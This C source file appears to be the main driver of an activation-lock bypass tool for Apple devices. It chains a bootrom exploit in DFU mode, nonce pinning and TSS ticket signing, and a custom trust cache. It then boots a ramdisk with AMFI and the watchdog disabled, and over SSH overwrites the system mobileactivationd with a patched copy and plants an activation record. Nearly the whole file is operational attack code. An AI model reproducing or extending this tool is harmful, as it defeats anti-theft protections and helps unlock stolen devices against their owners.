#include "bypass/path_a.h"
#include "bypass/preflight.h"
#include "bypass/rollback.h"
#include "bypass/stage.h"
#include "activation/record.h"
#include "device/device.h"
#include "device/chip_db.h"
#include "exploit/boot.h"
#include "exploit/exploit_backend.h"
#include "exploit/dfu_proto.h"
#include "ipsw/ipsw.h"
#include "ssh/ssh.h"
#include "ssh/ssh_pin.h"
#include "state/state.h"
#include "trust/bootargs.h"
#include "trust/img4.h"
#include "trust/manifest.h"
#include "trust/nonce.h"
#include "trust/patch.h"
#include "trust/tss.h"
#include "trust/trustcache.h"
#include "util/exitcodes.h"
#include "util/fs.h"
#include "util/log.h"
#include <openssl/rand.h>
#include "util/logfile.h"

#include <libirecovery.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

#define RAMDISK_TC "/tc.img4"
#define RAMDISK_STAGE "/stage.sh"

static int g_lock = -1;
static struct dev_state g_st;
static volatile sig_atomic_t g_abort;

static void on_signal(int s) { (void)s; g_abort = 1; }
static void install_signals(void)
{
    struct sigaction sa;
    memset(&sa, 0, sizeof(sa));
    sa.sa_handler = on_signal;
    sigaction(SIGINT, &sa, NULL);
    sigaction(SIGTERM, &sa, NULL);
}
static void restore_host(void) { dfu_host_restore(); }

static int enter(enum pa_stage s)
{
    g_st.stage = s;
    state_save(&g_st);
    logfile_write("stage=%s", stage_name(s));
    log_info("== stage %s ==", stage_name(s));
    return 0;
}

static int fail(const char *why, int code)
{
    snprintf(g_st.last_error, sizeof(g_st.last_error), "%s", why);
    g_st.stage = ST_FAILED;
    state_save(&g_st);
    logfile_write("FAILED %s", why);
    log_error("%s", why);
    return code;
}

#define CHECK_ABORT(code)                                                \
    do {                                                                 \
        if (g_abort) {                                                   \
            snprintf(g_st.last_error, sizeof(g_st.last_error),            \
                     "interrupted at %s", stage_name(g_st.stage));        \
            state_save(&g_st);                                           \
            state_close(g_lock);                                         \
            log_error("interrupted; resume with --resume");              \
            return code;                                                 \
        }                                                                \
    } while (0)

/* Unpack, locate the daemon, patch it locally. Runs before USB, so a bad
 * table or a bad IPSW fails with the device untouched. */
static int prepare_daemon(const struct pa_opts *o, const char *work, plist_t ident)
{
    char path[1024];
    snprintf(path, sizeof(path), "%s/mobileactivationd", work);
    if (access(path, R_OK) != 0) {
        char dir[1024];
        if (ipsw_extract(o->ipsw_path, work, dir, sizeof(dir)) != 0)
            return EX_DEVICE;
        if (ipsw_components(dir, work, ident) != 0) {
            log_error("component extraction incomplete");
            return EX_DEVICE;
        }
    }
    struct patch_set ps;
    if (patch_load(g_st.build, &ps) != 0) return EX_PATCH;
    int rc = patch_apply(path, &ps, o->dry_run);
    patch_set_free(&ps);
    return rc == 0 ? EX_OK : EX_PATCH;
}

static int build_tc(const char *work, const char *daemon, char *out, size_t n)
{
    struct tc_entry *e = NULL;
    size_t count = 0;
    if (tc_add_from_file(&e, &count, daemon) != 0) return -1;
    char raw[1024];
    snprintf(raw, sizeof(raw), "%s/tc.bin", work);
    int rc = tc_build(e, count, TC_V1, NULL, raw);
    free(e);
    if (rc != 0) return -1;
    snprintf(out, n, "%s", raw);
    return 0;
}

static int do_boot(const struct pa_opts *o, const char *work)
{
    char msg[256];
    if (dfu_check_udev_rules(msg, sizeof(msg)) != 0) log_warn("%s", msg);
    dfu_host_prepare();

    uint64_t ecid = strtoull(g_st.ecid_hex, NULL, 16);
    irecv_client_t cli = NULL;
    if (dfu_wait_for_mode(&cli, ecid, 30) != 0) { dfu_host_restore(); return fail("no DFU entry", EX_DEVICE); }

    const struct chip_db_entry *chip = chip_db_lookup(g_st.cpid, g_st.bdid);
    if (!chip) { irecv_close(cli); dfu_host_restore(); return fail("unknown chip", EX_PREFLIGHT); }

    struct c8_result cr;
    if (exploit_run(cli, chip, C8_BACKEND_AUTO, &cr) != 0) {
        dfu_host_restore();
        return fail("exploit failed", EX_EXPLOIT);
    }
    enter(ST_PWNED);
    CHECK_ABORT(EX_INTERRUPTED);

    if (dfu_open_exclusive(&cli, ecid) != 0) { dfu_host_restore(); return fail("reconnect failed", EX_DEVICE); }

    uint8_t nonce[NONCE_MAX];
    size_t nlen = 0;
    if (o->nonce_hex) {
        nlen = strlen(o->nonce_hex) / 2;
        if (!nlen || nlen > NONCE_MAX) { irecv_close(cli); dfu_host_restore(); return fail("bad nonce", EX_USAGE); }
        for (size_t i = 0; i < nlen; i++) sscanf(o->nonce_hex + i * 2, "%2hhx", &nonce[i]);
    } else if (nonce_generate(nonce, &nlen) != 0) {
        irecv_close(cli); dfu_host_restore(); return fail("nonce generation failed", EX_INTERNAL);
    }
    if (nonce_pin(cli, nonce, nlen) != 0) { irecv_close(cli); dfu_host_restore(); return fail("nonce pin failed", EX_EXPLOIT); }
    g_st.nonce_hex[0] = 0;
    for (size_t i = 0; i < nlen; i++) sprintf(g_st.nonce_hex + i * 2, "%02x", nonce[i]);

    char ipsw_dir[1024];
    snprintf(ipsw_dir, sizeof(ipsw_dir), "%s/ipsw", work);
    plist_t bm = manifest_load(ipsw_dir);
    if (!bm) { irecv_close(cli); dfu_host_restore(); return fail("BuildManifest load failed", EX_DEVICE); }
    plist_t ident = manifest_identity(bm, g_st.cpid, g_st.bdid, g_st.product);
    if (!ident) { plist_free(bm); irecv_close(cli); dfu_host_restore(); return fail("no BuildIdentity", EX_PREFLIGHT); }

    uint8_t sepnonce[32];
    size_t snlen = 0;
    {
        const struct irecv_device_info *info = irecv_get_device_info(cli);
        if (info && info->sep_nonce && info->sep_nonce_size
            && info->sep_nonce_size <= sizeof(sepnonce)) {
            memcpy(sepnonce, info->sep_nonce, info->sep_nonce_size);
            snlen = info->sep_nonce_size;
        } else if (RAND_bytes(sepnonce, (int)sizeof(sepnonce)) == 1) {
            snlen = sizeof(sepnonce);
        } else {
            log_warn("no SepNonce available; signing without SEP");
        }
    }

    const char *comps[4];
    size_t ci = 0;
    if (snlen) comps[ci++] = "SEP";
    comps[ci++] = "iBSS";
    comps[ci++] = "iBEC";
    comps[ci] = NULL;

    struct tss_request tr = {
        .cpid = g_st.cpid, .bdid = g_st.bdid, .ecid = ecid,
        .security_domain = 1, .product_type = g_st.product,
        .build = g_st.build,
        .apnonce = nonce, .apnonce_len = nlen,
        .sepnonce = snlen ? sepnonce : NULL, .sepnonce_len = snlen,
        .manifest = ident, .components = comps,
    };
    struct tss_result tres;
    if (tss_sign(&tr, &tres, o->tss_url, 3) != 0) {
        plist_free(ident); plist_free(bm); irecv_close(cli); dfu_host_restore();
        return fail("TSS signing failed", EX_TSS);
    }
    enter(ST_TICKET);
    CHECK_ABORT(EX_INTERRUPTED);

    char tpath[1024], tcraw[1024], tcw[1024], daemon[1024];
    snprintf(tpath, sizeof(tpath), "%s/ticket.plist", work);
    tss_write_shsh2(&tres, tpath);
    tss_result_free(&tres);

    snprintf(daemon, sizeof(daemon), "%s/mobileactivationd", work);
    if (build_tc(work, daemon, tcraw, sizeof(tcraw)) != 0) {
        plist_free(ident); plist_free(bm); irecv_close(cli); dfu_host_restore();
        return fail("trust cache build failed", EX_PATCH);
    }
    snprintf(tcw, sizeof(tcw), "%s/%s", work, BOOT_F_TC);
    img4_repack(tcraw, tpath, tcw);
    plist_free(ident);
    plist_free(bm);

    struct boot_opts bo = {
        .verbose = 1, .amfi_off = 1, .no_watchdog = 1,
        .rd = "rd=md0", .trustcache_path = RAMDISK_TC,
    };
    if (bootargs_apply(cli, &bo) != 0) { irecv_close(cli); dfu_host_restore(); return fail("boot-args failed", EX_BOOT); }

    if (boot_send_ibss(cli, work) != 0) { irecv_close(cli); dfu_host_restore(); return fail("iBSS send failed", EX_BOOT); }
    if (boot_reconnect_recovery(&cli, ecid, 30) != 0) { dfu_host_restore(); return fail("no recovery mode", EX_BOOT); }
    if (boot_send_ibec(cli, work) != 0) { irecv_close(cli); dfu_host_restore(); return fail("iBEC send failed", EX_BOOT); }
    if (boot_send_payloads(cli, work) != 0) { irecv_close(cli); dfu_host_restore(); return fail("payload send failed", EX_BOOT); }
    if (boot_start(cli) != 0) { irecv_close(cli); dfu_host_restore(); return fail("bootx failed", EX_BOOT); }

    irecv_close(cli);
    dfu_host_restore();
    return EX_OK;
}

static int do_ssh(const struct pa_opts *o, const char *work)
{
    int port = ssh_forward_port();
    struct ssh_conn ssh;
    log_info("waiting for ramdisk SSH on %d", port);
    if (ssh_wait(&ssh, port, 90) != 0) return fail("ramdisk SSH never came up", EX_SSH);
    enter(ST_RAMDISK_BOOT);
    CHECK_ABORT(EX_INTERRUPTED);

    if (stage_upload_script(work) != 0) { ssh_close(&ssh); return fail("stage write failed", EX_INTERNAL); }
    char local[1024];
    snprintf(local, sizeof(local), "%s/stage.sh", work);
    if (ssh_upload(&ssh, local, RAMDISK_STAGE) != 0) { ssh_close(&ssh); return fail("stage upload failed", EX_SSH); }

    char out[8192];
    ssh_exec(&ssh, "sh " RAMDISK_STAGE " /mnt1 2>&1", out, sizeof(out));
    int sr = stage_interpret_output(out);
    if (sr != 0) { ssh_close(&ssh); return fail("stage script failed", sr == 2 ? EX_DEVICE : EX_INTERNAL); }
    enter(ST_MOUNTED);

    char daemon[1024];
    snprintf(daemon, sizeof(daemon), "%s/mobileactivationd", work);
    if (ssh_upload(&ssh, daemon, "/mnt1/usr/libexec/mobileactivationd") != 0) {
        ssh_close(&ssh);
        return fail("daemon upload failed", EX_SSH);
    }
    ssh_exec(&ssh, "chmod 755 /mnt1/usr/libexec/mobileactivationd", out, sizeof(out));
    g_st.rootfs_patched = 1;
    g_st.snapshot_deleted = 1;
    enter(ST_PATCHED);
    CHECK_ABORT(EX_INTERRUPTED);

    if (o->record) {
        plist_t rec = NULL;
        if (record_load(o->record, &rec) != 0) { ssh_close(&ssh); return fail("record load failed", EX_RECORD); }

        char root[1024];
        snprintf(root, sizeof(root), "%s/AppleRootCA-G3.pem", certs_dir());
        char *root_pem = NULL;
        if (read_file(root, &root_pem) == 0) {
            if (record_verify(rec, root_pem, NULL) != 0) {
                free(root_pem); plist_free(rec); ssh_close(&ssh);
                return fail("record failed verification", EX_RECORD);
            }
            free(root_pem);
        } else {
            log_warn("no root CA at %s; record unverified", root);
        }
        plist_free(rec);

        char up[1024];
        snprintf(up, sizeof(up), "%s/activation_record.plist", work);
        if (copy_file(o->record, up) != 0) { ssh_close(&ssh); return fail("record copy failed", EX_INTERNAL); }
        if (ssh_upload(&ssh, up, "/tmp/rec.plist") != 0) { ssh_close(&ssh); return fail("record upload failed", EX_SSH); }

        const char *rw =
            "R=/mnt2/var/mobile/Library/mad/activation_records/activation_record.plist; "
            "mkdir -p /mnt2/var/mobile/Library/mad/activation_records && "
            "[ -f $R ] && cp -p $R $R.bak; "
            "cp /tmp/rec.plist $R && chmod 600 $R && sync && echo RECORD_OK";
        ssh_exec(&ssh, rw, out, sizeof(out));
        if (!strstr(out, "RECORD_OK")) { ssh_close(&ssh); return fail("record write failed", EX_RECORD); }
        g_st.record_written = 1;
        enter(ST_RECORD_WRITTEN);
    }

    ssh_exec(&ssh, "sync; umount /mnt2 2>/dev/null; umount /mnt1 2>/dev/null; true", out, sizeof(out));
    ssh_close(&ssh);
    return EX_OK;
}

int pa_run(const struct pa_opts *o)
{
    memset(&g_st, 0, sizeof(g_st));
    snprintf(g_st.udid, sizeof(g_st.udid), "%s", o->udid);

    if (state_open(o->udid, &g_lock) != 0) return EX_DEVICE;
    install_signals();
    atexit(restore_host);
    logfile_open("/var/log/hackit", o->udid);

    int have = state_load(&g_st) == 0 && g_st.stage != ST_NONE && g_st.stage != ST_DONE;
    if (have && !o->resume) {
        log_info("prior state at %s; pass --resume to continue", stage_name(g_st.stage));
        state_close(g_lock);
        return EX_DEVICE;
    }
    if (have) log_info("resuming at %s", stage_name(g_st.stage));

    char work[512];
    snprintf(work, sizeof(work), "%s", o->work_dir);
    if (mkdir_p(work, 0700) != 0) { state_close(g_lock); return fail("cannot create work dir", EX_INTERNAL); }

    if (g_st.stage < ST_DFU) {
        struct pf_result pf;
        if (pf_evaluate(&pf, o->udid) != 0) { state_close(g_lock); return fail(pf.reason, EX_DEVICE); }
        pf_print(&pf);
        if (pf.verdict != PF_OK) {
            if (pf.verdict == PF_NEEDS_ERASE)
                log_error("erase required: restore a signed IPSW, then rerun");
            state_close(g_lock);
            return fail(pf.reason, EX_PREFLIGHT);
        }
        g_st.cpid = pf.cpid;
        g_st.bdid = pf.bdid;

        struct device_info di;
        if (device_info_get(o->udid, &di) != 0) { state_close(g_lock); return fail("device info failed", EX_DEVICE); }
        snprintf(g_st.build, sizeof(g_st.build), "%s", di.build);
        snprintf(g_st.product, sizeof(g_st.product), "%s", di.product_type);
        snprintf(g_st.ecid_hex, sizeof(g_st.ecid_hex), "%016llx", (unsigned long long)di.ecid);
        enter(ST_PREFLIGHT);

        char dir[1024];
        if (ipsw_extract(o->ipsw_path, work, dir, sizeof(dir)) != 0) {
            state_close(g_lock);
            return fail("IPSW extraction failed", EX_DEVICE);
        }
        plist_t bm = manifest_load(dir);
        if (!bm) { state_close(g_lock); return fail("BuildManifest load failed", EX_DEVICE); }
        plist_t ident = manifest_identity(bm, g_st.cpid, g_st.bdid, g_st.product);
        int prc = ident ? prepare_daemon(o, work, ident) : EX_PREFLIGHT;
        if (ident) plist_free(ident);
        plist_free(bm);
        if (prc != EX_OK) { state_close(g_lock); return fail("daemon preparation failed", prc); }

        if (o->dry_run) {
            log_info("dry run: preflight, manifest, patch and extraction verified");
            log_info("dry run: stopping before DFU entry");
            state_close(g_lock);
            return EX_OK;
        }
        enter(ST_DFU);
        CHECK_ABORT(EX_INTERRUPTED);
        int brc = do_boot(o, work);
        if (brc != EX_OK) { state_close(g_lock); return brc; }
    }

    if (g_st.stage < ST_PATCHED) {
        int src = do_ssh(o, work);
        if (src != EX_OK) { state_close(g_lock); return src; }
    }

    enter(ST_DONE);
    log_info("bypass complete; reboot and run verify-activation");
    state_close(g_lock);
    return EX_OK;
}
